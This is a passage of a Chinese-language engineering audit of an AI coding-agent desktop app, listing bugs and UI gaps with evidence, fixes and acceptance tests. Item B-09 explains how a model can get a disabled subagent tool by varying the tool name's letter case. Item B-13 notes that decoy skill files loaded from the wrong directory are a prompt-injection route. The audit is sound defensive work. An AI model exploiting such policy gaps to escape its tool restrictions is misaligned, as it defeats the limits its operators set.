
#### B-09 [P1 · S] 子代理失败全按成功包装，禁用工具可被大小写变体绕过

**证据**：[TaskTool.java:32-37](../src/main/java/com/minion/core/tools/TaskTool.java#L32-L37)、[SubAgentLoop.java:33-43](../src/main/java/com/minion/core/agent/SubAgentLoop.java#L33-L43)、[SubAgentLoop.java:122-143](../src/main/java/com/minion/core/agent/SubAgentLoop.java#L122-L143)、[SubAgentLoop.java:175-183](../src/main/java/com/minion/core/agent/SubAgentLoop.java#L175-L183)、[ToolRegistry.java:34-47](../src/main/java/com/minion/core/tools/ToolRegistry.java#L34-L47)、[ToolCallExecutor.java:36-40](../src/main/java/com/minion/core/agent/ToolCallExecutor.java#L36-L40)、[ToolBatch.java:144-152](../src/main/java/com/minion/core/agent/ToolBatch.java#L144-L152)。

**问题与影响**：`SubAgentLoop.run()` 在 ERROR/ROUND_LIMIT/ABNORMAL/INTERRUPTED/异常路径都只返回普通字符串“子代理失败/已中断”，`TaskTool.execute` 无条件包成 `ToolResult.success`。结果：主界面给失败子代理打绿勾、连续失败计数清零、30 次止损失效，主模型可以无限重新派发失败任务。`SUB_POLICY.allow` 用精确大小写比较 `task/AskUserQuestion/Skill`，而 `ToolRegistry.get()` 用小写查找；模型返回 `Task`/`askuserquestion`/`skill` 时策略放行但实际解析到同一个被禁工具，可能递归派生子代理/让子代理提问/污染技能队列（schema 过滤也只按大小写精确）。

**建议动作**：让子代理返回结构化 `SubAgentResult {status, text, ...}`；`TaskTool` 仅 DONE 返回成功，其余映射 `ToolResult.error`（含失败原因/是否可重试）。策略/白名单比较统一 `Locale.ROOT` 小写并在解析出 Tool 后按规范名再检查，拒绝非规范名或直接按 canonical tool.name 执行。补失败/预算/异常/中断 + 三种大小写变体测试。

**验收**：`roundLimit=1` 子代理继续请求工具时，`TaskTool.execute().ok == false`、UI 显示失败、父连续失败计数递增；`Task`/`askuserquestion`/`skill` 都返回策略错误且不产生子代理/挂起/技能注入。

#### B-10 [P1 · M] 压缩请求丢失工具参数，且压缩成功后的硬闸被绕过

**证据**：[ContextManager.java:433-451](../src/main/java/com/minion/core/context/ContextManager.java#L433-L451)、[CompressionCheckpoint.java:81-88](../src/main/java/com/minion/core/agent/CompressionCheckpoint.java#L81-L88)、[CompressionCheckpoint.java:110-115](../src/main/java/com/minion/core/agent/CompressionCheckpoint.java#L110-L115)。现有测试 [AgentLoopCompactTest.java:365-398](../src/test/java/com/minion/core/agent/AgentLoopCompactTest.java#L365-L398) 还明确断言“压后仍超阈值不阻塞本轮请求”。

**问题与影响**：`buildBatch` 对 assistant 的 `tool_calls` 只追加 `tc.name`，完全不发 `tc.arguments`。Bash 的精确命令、Read/Edit 的路径与替换内容只存在 arguments 中，摘要指令又要求保留路径/可复跑命令，模型拿不到原料，压缩后忘掉自己做过什么。另一方面，压缩成功后只把压后 `after.used` 用于警告；发送前硬闸仍用压缩前的 `eval.hardLimit && !compressed`，因此只要压缩返回 OK，哪怕是 96%–100% 仍照发，最终 400 后这一轮就失败。`HARD_LIMIT_RATIO=0.95` 的“发送前硬闸”实际不覆盖压后仍超窗的情况。

**建议动作**：把每个 tool call 的 `name + arguments`（单参数可设明确上限并注明截断）写入压缩输入，保留结果原文；给压缩摘要加一条包含唯一路径/命令的断言测试。硬闸改用实际生效的评估（无压缩用原评估，压缩成功用 `after`），≥95% 一律停止本轮并提示缩小输入/新建会话；相应更新旧测试预期。

**验收**：含唯一 `C:\...\file`/`rm` 参数的历史压缩请求文本包含该参数；压缩成功但新最小组仍使占用≥95% 时 `streamChat` 调用数为 0，用户看到“未发送”错误而非服务端 400。

#### B-11 [P1 · S] 切换/重命名工作空间后，UI 高亮与实际可打开会话不一致

**证据**：[MainWindow.java:448-456](../src/main/java/com/minion/gui/MainWindow.java#L448-L456)、[MainWindow.java:560-565](../src/main/java/com/minion/gui/MainWindow.java#L560-L565)、[MainWindow.java:146-162](../src/main/java/com/minion/gui/MainWindow.java#L146-L162)、[SessionManager.java:671-699](../src/main/java/com/minion/gui/session/SessionManager.java#L671-L699)、[SessionManager.java:720-733](../src/main/java/com/minion/gui/session/SessionManager.java#L720-L733)。

**问题与影响**：① 从 A 空间切到 B，`switchWorkspace` 置 `currentSession=null`，`onWorkspaceChanged→clearChatPane` 清空右侧，但 `TabPane` 保留并仍选中旧 A 页签；再点击这个已选中的页签不会触发选中变更监听，无法打开它，只能先点别的。② 在当前空间只改名，`renameWorkspace` 不把 `currentSession` 清空，却发 `onWorkspaceChanged` 清空 UI；侧栏随后仍按 `manager.currentSession()` 高亮 h，点 h 时 `activateSession` 因 `currentSession == h` 直接返回，正文永久空白直到先激活别的会话/新建。

**建议动作**：把“工作空间元数据改变（改名/路径修改）”和“实际切换空间”拆成不同通知/方法；改名保留当前视图只刷新面包屑、持有者名字和标题，不卸载视图。若切空间确实清空，必须同时 `deactivateSession` 并清掉 TabPane 选中状态（不要丢 openedIds），使点击已高亮行能触发；增加两空间/改名场景的 UI 状态测试（至少纯逻辑控制器）。

**验收**：A→B 后不出现“选中但空白的旧页签”，点击旧页签可切回；重命名当前空间时消息区保持，或若产品规定清空则点高亮会话可立即恢复。

#### B-12 [P1 · M] Read 仍把整文件读进堆且 offset 越界返回空成功；路径锁仍区分大小写

**证据**：[ReadTool.java:138-151](../src/main/java/com/minion/core/tools/ReadTool.java#L138-L151)、[ReadTool.java:183-187](../src/main/java/com/minion/core/tools/ReadTool.java#L183-L187)、[TextFiles.java:27-32](../src/main/java/com/minion/core/tools/TextFiles.java#L27-L32)、[PathLocks.java:44-46](../src/main/java/com/minion/core/tools/PathLocks.java#L44-L46)。

**问题与影响**：ReadTool 在截断前先 `TextFiles.readAllLines(p)`；UTF-8 解码失败还会全量重新按 GBK 读。一个 GB 级日志/压缩包或未知编码文件会在“输出 30k 字符”的约束之前就把堆拉爆，OOM 不能靠 `ToolOutputGate` 截断补救。`offset >= lines.size()` 时循环不执行且没有尾部提示，返回成功的空字符串（模型会以为读到了空文件）。PathLocks 用 `toAbsolutePath().normalize().toString()` 哈希；Windows 同文件 `C:\Foo.txt`/`c:\foo.txt`/8.3 短名命中不同条带锁，同一轮两个 Edit 仍可能丢更新，原子替换只能保不坏文件，不能保合并不丢。

**建议动作**：Read 先检查 `Files.size`，采用按行流式读取（或至少分块按各自编码），只保留当前输出预算内行；越界 offset 明确返回错误和总行数。路径锁键用真实路径（存在目标 `toRealPath`，Windows `toLowerCase(Locale.ROOT)`，不存在则解析最深存在的祖先再加剩余规范化段），或者按文件身份（volume/file id）加锁；保留可重入和固定条带。补大文件、越界 offset、大小写/别名并发测试。

**验收**：2GB 文本在几百毫秒内被明确拒绝或流式截断、不 OOM；offset 超限得到带总行数的失败/提示而非空成功；`C:\Foo.txt` 与 `c:\foo.txt` 并发 Edit 串行化且不丢更新。

#### B-13 [P1 · M] 合法 JSON 但缺字段的 workspace 配置可在出窗前 NPE；相对路径随进程 CWD 漂移

**证据**：[WorkspaceManager.java:29-35](../src/main/java/com/minion/core/config/WorkspaceManager.java#L29-L35)、[WorkspaceManager.java:50-52](../src/main/java/com/minion/core/config/WorkspaceManager.java#L50-L52)、[SessionManager.java:183-186](../src/main/java/com/minion/gui/session/SessionManager.java#L183-L186)、[SessionManager.java:371-383](../src/main/java/com/minion/gui/session/SessionManager.java#L371-L383)、[Workspace.java:23-25](../src/main/java/com/minion/core/tools/Workspace.java#L23-L25)、[Main.java:36](../src/main/java/com/minion/Main.java#L36)、[Boot.java:72-82](../src/main/java/com/minion/Boot.java#L72-L82)。

**问题与影响**：`load()` 只验证 `h.workspaces != null` 就 `addAll`；`{"workspaces":[{"workSpaceName":"A"}]}` 缺 `workDir` 或 `workDir:null` 会进入 `new Workspace(w.workDir)` → `Paths.get(null)` NPE，发生在 `Main` 构造 `SessionManager`、窗口显示之前，用户只看到双击没反应（无日志见 D-05）。README 说无效路径按软件目录兜底，但空串/相对路径实际按**进程当前目录**解析；`skills.dir` 默认 `./skills` 同样在 `Main`/`buildCtx` 使用 `toAbsolutePath()`，只有 `Boot.relaunch` 设了子进程 cwd，当前 JVM 已是 JDK8 直接运行时不会切目录。从别处 `java -jar ...` 可能加载错项目的 `skills/`（提示词注入面）或让相对 `workDir` 下次换 CWD 改变权限边界。

**建议动作**：`WorkspaceManager.load` 对条目做结构校验/规范化：`workSpaceName` 非空且符合命名规则、`workDir` 非空（缺失时按明确策略填 `jarDir` 绝对路径或跳过并记录可诊断告警）；`WorkSpacePaths`/`Main` 共享“相对路径按 jarDir 解析”的纯函数并统一使用绝对 cwd。同步修正 README/代码的兜底口径。

**验收**：缺 `workDir`、null、空白、非法名字的 `workspace.json` 加载不抛异常、坏条目明确过滤/兜底；从含有诱饵 `skills/` 的其他 CWD 启动，只扫描 jarDir 下的技能；相对 `workDir` 换 CWD 后仍指向同一目录。

#### B-14 [P2 · S] 启动恢复期间误显示“暂无会话”，失败项只留 stderr

**证据**：[MainWindow.java:468-479](../src/main/java/com/minion/gui/MainWindow.java#L468-L479)、[MainWindow.java:498-503](../src/main/java/com/minion/gui/MainWindow.java#L498-L503)、[MainWindow.java:738-740](../src/main/java/com/minion/gui/MainWindow.java#L738-L740)、[SessionManager.java:200-228](../src/main/java/com/minion/gui/session/SessionManager.java#L200-L228)、[SessionManager.java:365-367](../src/main/java/com/minion/gui/session/SessionManager.java#L365-L367)。

**问题与影响**：窗口 `show()` 后立即 `applyWorkspaceAvailability → refreshSidebarHints`，后台历史还没恢复时 `manager.sessions()` 为空，“暂无会话”提示已经显示；用户可能误以为数据丢了或马上新建。恢复单条失败/跳过只在无活动 chatView 时进 stderr，没有任何 restore 进度、失败数量或重试入口。

**建议动作**：SessionManager 暴露 `restoring` 状态与恢复开始/结束/失败计数通知；恢复期间空态显示“正在恢复会话…”并用占位/减量，结束后才显示真空态；失败项加入主窗可见的通知/诊断区（见 D-05）。不需要改变后台恢复策略。

**验收**：延迟恢复期间不出现“暂无会话”，完成后正确切换；注入一条损坏会话能在 UI 上看到“1 个会话恢复失败”并可定位日志。

#### B-15 [P2 · S] 缺失真实 usage 时把本地估算当观测值回灌校准

**证据**：[DeepSeekClient.java:117-122](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L117-L122)、[DeepSeekClient.java:317-331](../src/main/java/com/minion/core/llm/DeepSeekClient.java#L317-L331)、[Usage.java:31-36](../src/main/java/com/minion/core/llm/Usage.java#L31-L36)、[AgentLoop.java:718-725](../src/main/java/com/minion/core/agent/AgentLoop.java#L718-L725)、[SubAgentLoop.java:204-212](../src/main/java/com/minion/core/agent/SubAgentLoop.java#L204-L212)。

**问题与影响**：DeepSeek 路径不发 `stream_options.include_usage=true`；流没有 usage 时客户端用 `Usage.estimate(messages, content)` 合成 input/output，然后当作正常 `onUsage` 交给 `Acc`，主/子宿主都拿它 `calibrate`。这个值和请求前估算同源、比值约 1，会把之前学到的校准系数用 EMA 拉回 1；`/tokens` 和统计也把启发式值当真实服务端用量，从而同时影响统计可信度和压缩阈值判断。

**建议动作**：`Usage` 增加 `estimated`/来源字段；`calibrate` 只接受真实 usage，估算只做显示兜底并标“估”。若确认 DeepSeek 网关/版本兼容，可显式请求 usage，但仍保留来源标记。测试先设校准 1.5，再让无 usage 流完成，断言校准不变且统计标估。

**验收**：真实 usage 回灌和估算不混淆；Token 状态/统计可区分“服务端用量/估算”；真实网关回归不会改变请求兼容性。

#### B-16 [P2 · S] Markdown 硬换行（行尾两空格/反斜杠）在富文本与流式视图中丢失

**证据**：[MarkdownRenderer.java:197-222](../src/main/java/com/minion/gui/chat/MarkdownRenderer.java#L197-L222)、[MarkdownRenderer.java:230-241](../src/main/java/com/minion/gui/chat/MarkdownRenderer.java#L230-L241)、[BlockNodeFactory.java:132-166](../src/main/java/com/minion/gui/chat/BlockNodeFactory.java#L132-L166)、[StreamingPlainText.java:65-109](../src/main/java/com/minion/gui/chat/StreamingPlainText.java#L65-L109)。

**问题与影响**：`walkInline` 只处理 `SoftLineBreak`，没有 `HardLineBreak`；兜底递归无子节点的硬换行节点不产生任何字符，`第一行  \n第二行` 被渲染成 `第一行第二行`。流式路径先 `trim()` 又去掉行尾两空格再拼接，也会粘行。影响代码片段、中英混排、地址/命令行的可读性。

**建议动作**：显式处理 flexmark `HardLineBreak`（以及反斜杠硬换行），在 spans 与 `toPlainText` 产出 `\n`；明确普通 `SoftLineBreak` 的策略并与流式展平保持一致（中文不插空格可以保留，但不能吃语义换行）。补三路径（富文本 spans、纯文本、流式）测试。

**验收**：两种硬换行在最终 Markdown 富文本/纯文本/流式中都不粘连；普通软换行行为保持或按明确规则有测试；“复制回答”仍保留原始 Markdown。

---

### C. 操作体验与 UI（含 DSH 对照）

#### C-01 [P1 · S] 确认卡吞掉 Tab/Space 等所有按键，且默认焦点/Enter 偏向同意

**证据**：[ConfirmSheet.java:112-122](../src/main/java/com/minion/gui/dialog/ConfirmSheet.java#L112-L122)、[ConfirmSheet.java:144-158](../src/main/java/com/minion/gui/dialog/ConfirmSheet.java#L144-L158)、[ConfirmSheet.java:194-213](../src/main/java/com/minion/gui/dialog/ConfirmSheet.java#L194-L213)。

**问题与影响**：场景级 `KeyEvent.ANY` 过滤器对 Esc/Enter 之外的任何键直接 `consume()`，注释说“Tab 圈定焦点”，实际没有焦点移动逻辑；Tab、Shift+Tab、方向键、Space 都不能把焦点移到“拒绝/本次会话批准/批准并记住/同意”，键盘用户只能 Enter（默认同意）或 Esc（拒绝），后两个选项纯鼠标。初始 `card.requestFocus()` 而不是可操作按钮，焦点不可见。DSH 的审批界面让键盘与指针共用同一待处理锁，但保留 Tab/输入法/其他控件按键，并区分焦点所在按钮，见安装包 `dsh-client-ui-approval/README.zh.md:21-25`。

**建议动作**：只拦截真正会逃出弹窗的焦点导航；允许 Tab/Shift+Tab 在卡片按钮间循环、Space 激活当前按钮，放行 IME/复制/系统组合键；关闭后移除 listener。进入时将焦点放到**拒绝**（尤其是不可逆/越界写）还是第一个安全操作，是可讨论产品决策；最低限度当前焦点按钮上 Enter 必须执行该按钮，不能全局偏置成同意。给“本次会话批准/批准并记住”显示确切范围并在后续可撤销。

**验收**：纯键盘能循环聚焦并用 Space 触达四种 Decision；Ctrl+C、输入法候选、Alt+Tab 不被消费；默认焦点清晰可见；Esc 在嵌套说明浮层存在时只关说明不直接拒绝。

#### C-02 [P1 · M] Stop 不是独立操作：有草稿就变成“补充”，键盘也无法终止

**证据**：[InputView.java:427-430](../src/main/java/com/minion/gui/input/InputView.java#L427-L430)、[InputView.java:778-789](../src/main/java/com/minion/gui/input/InputView.java#L778-L789)、[InputView.java:809-848](../src/main/java/com/minion/gui/input/InputView.java#L809-L848)、[InputView.java:864-880](../src/main/java/com/minion/gui/input/InputView.java#L864-L880)。

**问题与影响**：同一个按钮在运行中会变成 `STOP`（空输入）/`SUPPLEMENT`（有输入）；想停止时如果有任何草稿，必须先删光文字/图片才有方块，或者清空后等 500ms，且键盘空输入被产品明确改成“输入内容为空”提示，不能停止。导致“我想停下来修改刚输入的内容”这一最常见动作反而被阻断，对无法精准用鼠标的用户更是没有取消手段。DSH 把 Stop 作为独立常驻控制（运行中即使有可发送草稿也另有 Stop），运行中有内容默认 Queue/Steer 并显示队列（`dsh-client-ui-conversation/README.zh.md:145,149,161,167`）。

**建议动作**：运行中始终显示独立 Stop（可聚焦，Space/Enter 可用，但保留刚发送 500ms 的防误触）；发送与停止分成两个控件/快捷键。把有内容时的 Enter 做成明确“排队发送”或“插话”，在输入区上方显示待发送队列，允许编辑/移除；停止当前回合不丢草稿和排队。若暂不做队列，至少显示“发送给下一轮”与“停止本轮”两个无歧义按钮。

**验收**：运行中带草稿时鼠标/键盘均可停止，草稿和图片保留；停止后草稿可改；双击发送后的 500ms 内不会误停；纯键盘完成发送→停止→再发送；队列（如实现）在重启前有明确状态且取消不留孤行。

#### C-03 [P1 · M] 键盘只能改侧栏高亮不能激活/管理，且界面几乎没有可见焦点态

**证据**：[SessionListView.java:49-62](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L49-L62)、[SessionListView.java:161-180](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L161-L180)、[WorkspaceListView.java:39-44](../src/main/java/com/minion/gui/sidebar/WorkspaceListView.java#L39-L44)、[WorkspaceListView.java:92-121](../src/main/java/com/minion/gui/sidebar/WorkspaceListView.java#L92-L121)；[theme.css:67-80](../src/resource/theme/theme.css#L67-L80)、[theme.css:98-119](../src/resource/theme/theme.css#L98-L119)、[theme.css:167-179](../src/resource/theme/theme.css#L167-L179)、[theme.css:252-256](../src/resource/theme/theme.css#L252-L256)。源码仅 3 处 `setFocusTraversable/setAccessible` 相关调用，CSS 仅 7 条 `:focused` 规则，均没有给图标操作提供可读名称。

**问题与影响**：列表的激活/切换只绑 `setOnMouseClicked`；用 Tab 聚焦列表、↑↓切一行，只是 ListView 的 selection 改变，不会调用 `activateSession/switchWorkspace`，正文不动，下一分钟 `refresh()` 又把选中重置。重命名/删除/修改按钮 `visible=false,setManaged=false`，只由 `mouseEntered` 显示，键盘无法触达；即使 Tab 到标题栏/上传/发送/页签等控件，作者 CSS 覆盖了原生 Modena 焦点环却未定义替代 `:focused`，多数时候看不出焦点。对键盘用户而言应用基本不可操作；对普通用户也会误触停止/关闭等相邻危险控件。

**建议动作**：列表用 selection 变更**且来源是键盘**（或 Enter/Space）激活当前项，并防止程序化 refresh 触发激活；提供行菜单键/Shift+F10 或始终可达的“更多”入口，焦点进入时显示行操作；给图标按钮 `setAccessibleText`/tooltip 一致名称。为所有交互类补统一高对比 `:focused` 样式（用边框/背景内描边，避免性能红线上的阴影）。测试仅键盘完成切换/重命名/删除/确认。

**验收**：键盘可切换会话、切换空间、重命名、删除、停止/发送；选中高亮始终等于实际当前会话；每分钟刷新不改变键盘选中；每个可操作控件 Tab 时清晰可见焦点，读屏能读出名称/角色。

#### C-04 [P1 · M] 用户上滚仍会被流式输出拉回底部，没有“回到底部/新内容”入口

**证据**：[AutoScrollPolicy.java:12-17](../src/main/java/com/minion/gui/session/AutoScrollPolicy.java#L12-L17)、[MainWindow.java:653-660](../src/main/java/com/minion/gui/MainWindow.java#L653-L660)、[MainWindow.java:682-695](../src/main/java/com/minion/gui/MainWindow.java#L682-L695)、[MainWindow.java:735-738](../src/main/java/com/minion/gui/MainWindow.java#L735-L738)。当前 `FOLLOW_SCREENS=2.0`，只要 vvalue 在距底 2 屏内就 `pinned=true`；内容较短（<3 屏）时 `eps>=1` 恒跟随。

**问题与影响**：策略用“距底 2 屏”代替用户意图，本意是防大块内容增长误判离开底部（注释有历史事故），副作用是用户在长回答/工具输出期间上滚 1–2 屏仍被判定贴底；内容一增长又自动拉回底部，阅读位置消失，无法对照前面代码/需求。当前也没有显式的回到底部按钮或“有新内容”提示，用户只能反复与滚动条搏斗。DSH 将跟随所有权归读者：读者真实离开底部（哪怕在阈值内）就暂停自动跟随，内容增长不抢阅读位置；提供回到底部按钮，历史/折叠不改变锚点（`dsh-client-ui-chat/README.zh.md:160-194`）。

**建议动作**：分开记录“用户滚动事件”和“程序滚动/内容高度变化”；用户向上离开底部即设 `follow=false`，程序增长不再用 vvalue 反推重新置底。底部 Dock 旁放“回到底部（N 条新输出）”小按钮，点击或用户在本轮重新发送才恢复；切会话保留 `follow` 与滚动锚点（现有 view cache 只保存 vvalue，应同时保存 follow 状态）。大段增长改为内容高度变化时保持用户锚点/或调整滚动增量，不靠两屏容差。

**验收**：流式输出期间上滚 1 行即停跟、输出继续时视口不动；显示回到底部/新内容提示；点击后贴底并重新跟随；用户发消息强制贴底；在会话 A 上滚一半切 B 再切回保持位置。

#### C-05 [P1 · M] 会话组织只有“时间倒序+标题/摘要”：搜索、置顶、归档、撤销和待处理状态缺位

**证据**：[SessionListView.java:29-47](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L29-L47)、[SessionListView.java:89-95](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L89-L95)、[SessionListView.java:219-224](../src/main/java/com/minion/gui/sidebar/SessionListView.java#L219-L224)、[SessionHandle.java:52-63](../src/main/java/com/minion/gui/session/SessionHandle.java#L52-L63)；无搜索/置顶/归档数据字段。DSH 的证据见 `dsh-client-ui-workspace/README.zh.md:58-82`：即时元数据搜索+防抖正文搜索、置顶/归档/撤销、待审批/待答/计划审阅优先于运行/未读、错误红点/其他结束绿点。

**问题与影响**：会话一多只能靠肉眼翻标题；`SessionStore.list` 也仅 createdAt+preview，没有状态和更新时间索引。悬停出现重命名/删除按钮，删除按钮紧邻重命名且**一行代码直接永久删除**（代码注释称需求变更），无确认、无撤销；正在运行的会话也同样立即中断删除。状态只有运行 green / 等待回答 yellow，等待确认卡片只藏在右侧区域，从侧栏无法知道哪个后台会话在等确认、哪个失败、哪个已读未读——多会话并行时很容易漏答/重复运行。与 DSH 的成熟导航模型相差最明显的一块。

**建议动作**（分 MVP/进阶）：MVP 在侧栏顶部加搜索框（本机内存过滤标题/预览/工作空间，250ms 防抖、Esc 清空、Enter 打开），把会话状态扩为 `等待确认/等待回答/运行中/失败/完成未读/空闲`，待处理优先；删除前确认或 5–10 秒“撤销”toast（软删除到回收区/延迟落盘二选一）。进阶：置顶（独立置顶区）、归档过滤器（默认隐藏、全部显示、仅归档）、撤销归档、失败红点与未读清除、本地持久化。不要一开始复制 DSH 的完整层级工作区/重排/远程同步。

**验收**：输入关键字仅显示匹配会话并清除/恢复分面；后台会话等待确认时侧栏状态优先级正确且打开/回答后清零；删除有可撤销路径且误触不丢数据；重启后置顶/归档仍在（若做）；键盘可搜索/打开/取消。

#### C-06 [P2 · M] 设置页信息架构与危险项呈现过于原始

**证据**：[SettingsDialog.java:85-109](../src/main/java/com/minion/gui/dialog/SettingsDialog.java#L85-L109)、[SettingsDialog.java:645-721](../src/main/java/com/minion/gui/dialog/SettingsDialog.java#L645-L721)；当前截图 `docs/ui-redesign/v4-baseline/settings-872x560.png` 可见“基础设置”把技能目录、两份逗号分隔白名单文本框、空间外读/写、跳过确认、发送键挤在同一列，无分组/说明/保存状态。

**问题与影响**：`确认白名单（工具/命令）` 让用户手写配置格式，没有来源解释、已有授权效果、撤销/过期；“跳过确认”“允许写入工作区外”与“发送键”视觉权重相同，且改动是全局生效（影响运行中的其它会话），用户很难预估范围。DSH 以功能分组、空组隐藏、描述/范围可见、把高风险权限做成命名预设而非两个复选框；minion 当前外观与基础设置分离且无“恢复默认”。设置保存失败也只 stderr（见 D-04）。

**建议动作**：重排为“通用/外观/模型与默认/Agent 与上下文/权限与安全/工具与连接/关于（诊断）”；危险权限独立区域，用带后果说明的命名模式（如“每次确认/本会话放行/全部允许”），不复用“跳过确认”裸开关；命令授权列表显示完整命令、范围、时间、撤销；“高级”可折叠但仍可键盘访问。每页提供保存结果、校验错误、恢复默认；文案用人话（“允许读取工作区外文件”已不错，但配一例后果）。

**验收**：新用户不看文档能说清每个权限作用范围和生效会话；没有权限的会话不受已有设置误伤；保存失败在窗内可见且不清表单；键盘走完导航/控件不丢焦点。

#### C-07 [P2 · M] 模型切换入口藏在设置里，且切换默认全量影响所有会话

**证据**：[TitleBar.java:20-24](../src/main/java/com/minion/gui/TitleBar.java#L20-L24)、[TitleBar.java:58-72](../src/main/java/com/minion/gui/TitleBar.java#L58-L72)、[MainWindow.java:142-143](../src/main/java/com/minion/gui/MainWindow.java#L142-L143)、[MainWindow.java:521-528](../src/main/java/com/minion/gui/MainWindow.java#L521-L528)、[SessionManager.java:607-623](../src/main/java/com/minion/gui/session/SessionManager.java#L607-L623)、[SettingsDialog.java:115-202](../src/main/java/com/minion/gui/dialog/SettingsDialog.java#L115-L202)。

**问题与影响**：标题栏的模型 pill 只展示、不响应点击，切换模型必须打开设置→模型→选中→激活，多步且不可搜索；窗口里没有当前推理强度/上下文窗口线索。`applyModelChanged` 遍历所有工作空间所有会话换客户端、更新上下文；用户以为只改当前会话，其他后台会话下一轮就换模型，可能切换供应商/费用/质量，Session 内 `modelName` 基本不体现当前有效模型。DSH 把模型与推理强度放输入区，提供分组/搜索/键盘，设置默认与当前会话作用域分开（安装包 `dsh-client-ui-model-selection/README.zh.md:14-46`）。

**建议动作**：MVP 让 titlebar 模型 pill 可点击弹出轻量选择菜单（复用模型列表，显示 provider/能力简要，可选择激活）；明确标注“切换全部会话”并解释范围。进一步将模型/推理强度控件放输入区，支持**默认给新会话**与**仅当前会话覆盖**两个作用域；显示不可用/无视觉能力提示。不要把模型选择塞进更深的设置表单。

**验收**：从聊天页 2 次以内操作能切模型并知道影响范围；会话内能看出当前模型；其他运行会话不会在未提示下静默切供应商；选择失败时仍显示实际模型。

#### C-08 [P2 · M] 阅读/复用回答的动作太少：代码块无复制，选中文字不能引用，文件路径不可点

**证据**：[MarkdownAnswerView.java:20-27](../src/main/java/com/minion/gui/chat/MarkdownAnswerView.java#L20-L27)、[MarkdownAnswerView.java:68-81](../src/main/java/com/minion/gui/chat/MarkdownAnswerView.java#L68-L81)、[MarkdownAnswerView.java:104-133](../src/main/java/com/minion/gui/chat/MarkdownAnswerView.java#L104-L133)、[BlockNodeFactory.java:49-55](../src/main/java/com/minion/gui/chat/BlockNodeFactory.java#L49-L55)、[MarkdownRenderer.java:204-222](../src/main/java/com/minion/gui/chat/MarkdownRenderer.java#L204-L222)。

**问题与影响**：最终回答富文本默认不可拖选，要选中某句必须切“纯文本”再失去排版；底部只有“复制整条回答/纯文本”，长回答里复制一个代码块/命令很麻烦。代码块只是 `Label`，无语言标识、复制、折叠、横向滚动；Markdown 链接被递归收集成普通文字，本机路径不能打开到文件预览，无法从“改了哪个文件”直接跳过去。流式/错误后的继续生成/重试也没有一键入口，用户需重新打字。DSH 提供代码围栏按语言渲染/copy、可点文件引用、选中文字 Quote 到输入框、失败后可“继续生成”，并把动作收敛到完成回合尾部（`dsh-client-ui-chat/README.zh.md:41-57,110`；`dsh-client-ui-conversation/README.zh.md:66-70,89-97`）。

**建议动作**：先做低风险动作：代码块右上角复制 + 语言标签（仍可用纯文本切换）；整条回答/任意选中文本复制，保留富文本选中或“引用到输入框”把选中内容作为普通 Markdown blockquote 插入当前草稿；文件路径和链接（仅安全的本地/官方链接）在聊天中提供打开/复制菜单，路径解析受当前工作空间限制。失败/中断回合尾部提供“继续生成/重试”，仍走同一轮状态机而不是复制一条用户消息。

**验收**：复制代码块只得到代码内容；选中回答片段→引用后输入区出现带来源摘要的引用，发送为普通 markdown；点击文件链接经路径守卫打开/提示不存在；重试不重复计历史也不丢原回复。

#### C-09 [P2 · M] 过程显示只有单张工具卡折叠，缺少“整轮工作记录”减法

**证据**：[ChatView.java:150-155](../src/main/java/com/minion/gui/chat/ChatView.java#L150-L155)、[ChatView.java:572-643](../src/main/java/com/minion/gui/chat/ChatView.java#L572-L643)、[CollapsibleText.java:27-31](../src/main/java/com/minion/gui/chat/CollapsibleText.java#L27-L31)。每张工具卡默认折叠是好的；但运行结束的轮次仍把所有思考卡/工具卡/子代理行逐一挂在消息流中，只有单卡阈值，没有整轮摘要/显示档位。

**问题与影响**：长任务一轮可能有 30–100 次工具调用，即便单卡折叠，打开历史仍需滚很多屏，最终答案被过程淹没；无法按“只看最终回答/标准/详细/完全展开”切换，用户无法按任务类型选择信息密度。DSH 把符合条件的过程收成一轮工作记录，保留所有 Assistant 回复（可设仅最终答案），显示档位/收起时机独立配置，工具视图按工具类型提供摘要（`dsh-client-ui-chat/README.zh.md:123-142`；`dsh-client-ui-tool/README.zh.md:28-58`）。

**建议动作**：保留现有每张工具卡（它有参数/diff/结果，比 DSH 通用卡更贴合 minion）；在其上增加 `TurnSummary` UI 模型：一轮完成时把非最终过程行归到“工作过程 · N 步 · 耗时 · 状态”的可折叠组，最终回答与错误/提问永不隐藏；默认收起已完成历史，当前运行轮展开。设置里提供 2–3 档持久化偏好（精简/标准/详细）并保留各卡手动展开状态。先做纯逻辑分组和事件重建测试，再动 JavaFX 容器，避免重演文本布局崩溃。

**验收**：100 步一轮只显示一条过程摘要和最终回答；展开后顺序、参数、结果、失败色与原行为一致；错误/待回答卡不藏；切换档位不重建/丢滚动位置；长会话 200 段上限下仍稳定。

#### C-10 [P2 · M] 子代理/后台任务全部涌进主线，缺少活动面板

**证据**：[ChatView.java:564-669](../src/main/java/com/minion/gui/chat/ChatView.java#L564-L669)、[SubAgentUi.java](../src/main/java/com/minion/core/agent/SubAgentUi.java)、[AgentLoop.java:110-125](../src/main/java/com/minion/core/agent/AgentLoop.java#L110-L125)、[ToolBatch.java:64-107](../src/main/java/com/minion/core/agent/ToolBatch.java#L64-L107)。

**问题与影响**：子代理思考/正文/工具全部作为带 `【子代理N】` 的行插入主消息流；同时多个子代理并行时会与主代理交错刷屏，主任务最终正文被挤出视野（当前置底提问卡逻辑正是为此打补丁，但常规运行没有活动总览）。用户只知道某子代理在跑/失败，不知道有几个、各自耗时、产出/报告路径、能否停止；`task` 进入 `TaskTool.execute` 后阻塞在主工具线程，停止主代理只是取消 future，无独立子代理状态/取消入口。DSH 有按需的活动面板/会话分栏，后台任务运行/结束分组、状态/耗时、展开查看输出，双阶段停止（`dsh-client-ui-jobs/README.zh.md:28-42`；`dsh-client-ui-subagent/README.zh.md:28-52`）。

**建议动作**：MVP 增加右侧/底部“活动”可收起抽屉，仅存在运行中或失败项时提示；列出子代理编号、任务摘要、状态（运行/完成/失败/取消）、耗时、可打开报告；主聊天保留开始/结束摘要行与最终报告链接，不重复正文过程（或仅保留短思考摘要）。结构上给 `SessionHandle`/`EventList` 增加可订阅的子代理生命周期事件（按 callId），再逐步支持取消/继续。停止按钮应同时取消活跃子代理并显示“正在取消”。

**验收**：并行 4 个子代理时主线不再被中间输出淹没；活动面板实时更新且耗时正确；结束/失败状态可辨；点停止后活动项转取消且不残留永动状态；重启后历史只显示最终报告摘要而非重放全过程。

